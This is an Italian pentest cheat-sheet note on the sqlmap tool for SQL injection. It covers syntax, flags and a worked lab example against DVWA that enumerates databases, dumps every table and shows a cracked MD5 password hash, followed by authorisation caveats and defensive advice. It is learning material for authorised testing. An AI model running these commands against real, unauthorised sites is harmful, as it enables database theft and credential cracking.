---
tags: [tool, cybersec, web-appsec, exploitation]
aliases: []
ports_protocols: [HTTP/80, HTTPS/443]
privileges: "user"
opsec_noise: "Rumoroso (invia numerose richieste HTTP con payload SQLi)"
date: 2026-12-13
---

# 🛠️ sqlmap

## 📖 Descrizione e Funzionamento

**SQLmap** ([sqlmap.org](https://sqlmap.org)) è uno strumento open-source, incluso di default in Kali Linux e Parrot OS, progettato per automatizzare il rilevamento e lo sfruttamento delle vulnerabilità di **SQL Injection (SQLi)** e l'estrazione di dati dai database di backend.

## 💻 Sintassi Base / Avvio

```bash
sqlmap -u "<URL>" --cookie="<cookie>" --dbs
sqlmap -u "<URL>" --cookie="<cookie>" -D <db> --dump-all
```

## 🚩 Opzioni, Flag e Moduli Principali

- `-u "<URL>"` → **Target URL:** Specifica l'URL con il parametro vulnerabile.
- `--cookie="<cookie>"` → **Sessione:** Passa i cookie di sessione (es. `PHPSESSID`) per test autenticati.
- `--dbs` → **Enumera Database:** Estrae l'elenco dei database disponibili sul DBMS.
- `-D <db> --dump-all` → **Dump Completo:** Estrae tutte le tabelle, colonne e righe del database specificato, avviando automaticamente il cracking a dizionario degli hash rilevati.
- `--drop-set-cookie` → **Gestione Cookie:** Consigliato in caso di problemi con boolean-based blind SQLi.

## 🚀 Utilizzi Pratici e Analisi Output

### 1. Automazione dell'exploitation SQL Injection

- **Obiettivo:** Automatizzare l'identificazione di SQLi (Union-based, Blind, Error-based, Time-based) ed estrarre dati dal DBMS.
- **Comando:**
  ```bash
  sqlmap -u "http://10.1.1.14/dvwa/vulnerabilities/sqli/?id=test&Submit=Submit" --cookie="security=low; PHPSESSID=1558e11b491da91be3b68e5cce953ca4" --dbs
  sqlmap -u "http://10.1.1.14/dvwa/vulnerabilities/sqli/?id=test&Submit=Submit" --cookie="security=low; PHPSESSID=1558e11b491da91be3b68e5cce953ca4" -D dvwa --dump-all
  ```
- **Output di esempio e lettura:**
  ```text
  Parameter: id (GET)
      Type: boolean-based blind | error-based | AND/OR time-based blind | UNION query
  back-end DBMS: MySQL >= 4.1
  available databases [7]: [*] dvwa [*] information_schema ...
  [INFO] cracked password 'password' for hash '5f4dcc3b5aa765d61d8327deb882cf99'
  ```
  > **Analisi:** Identifica i vettori sfruttabili sul parametro `id`, enumera i database e cracka automaticamente gli hash MD5 nella tabella `users`. Repository: [github.com/sqlmapproject/sqlmap](https://github.com/sqlmapproject/sqlmap).

## ⚠️ Note Operative, Limiti e Falsi Positivi

- **Privilegi e Requisiti:** Utente standard; richiede autorizzazione esplicita nelle *Rules of Engagement* (test invasivi su DB di produzione possono causare corruzioni).
- **Limiti e Falsi Positivi:** Può essere bloccato da WAF o richiedere tuning manuale in presenza di filtri complessi.

## 🛡️ Rilevamento e Difesa (Blue Team)

- Adottare **query parametrizzate** (es. `PreparedStatement`), disabilitare errori verbosi del DB e monitorare pattern SQLi nei log WAF.

## 🔗 Argomenti Correlati

- **Teoria:** [[sql-injection]]
- **Tool correlati:** [[burp-suite]] · [[owasp-zap]] · [[nc]]
- **Playbook:** N/D
